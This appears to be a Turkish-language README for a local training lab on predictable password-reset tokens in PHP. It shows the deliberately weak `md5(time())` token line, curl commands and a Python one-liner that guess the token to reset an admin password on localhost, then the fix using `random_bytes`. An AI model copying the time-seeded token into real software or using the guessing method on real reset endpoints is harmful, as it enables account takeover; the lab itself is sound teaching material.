# Predictable (time-seeded) reset token

`reset.php` reset token'ını `md5(time())` ile üretiyor — tamamen zamana bağlı, tahmin edilebilir.

## Zafiyet
```php
$token = md5((string)time());   // seed = o anki saniye → predictable
```
Saldırgan token'ı göremez ama **üretim anını** bilir (reset'i kendi tetiklediği an). O anın
etrafındaki birkaç saniye için `md5(t)` hesaplayıp hepsini dener → biri tutar.

## Akış
```
POST ?action=request  (username)                  -> token üretir, "mail gönderildi" (token gizli)
POST ?action=reset    (username, token, password) -> token doğruysa parola değişir
```

## Çalıştırma
```bash
cd WeakRandomness/Labs/predictable_token
php -S localhost:8000                      # 1. terminal
python3 exploit.py admin hacked123          # 2. terminal, pip install requests
```

## Elle doğrulama
```bash
curl -X POST "http://localhost:8000/reset.php?action=request" --data "username=admin"
# AYNI saniyede token'ı hesapla:
python3 -c "import hashlib,time;print(hashlib.md5(str(int(time.time())).encode()).hexdigest())"
curl -X POST "http://localhost:8000/reset.php?action=reset" --data "username=admin&token=<hash>&password=hacked123"
```

## Fix
- Token'ı CSPRNG ile üret: `bin2hex(random_bytes(32))`.
- Zamanla veya tahmin edilebilir girdiyle seed'leme.
- Token'ı kısa ömürlü yap, kullanımdan sonra geçersiz kıl.

## Temizlik
```bash
rm -f tokens.json
```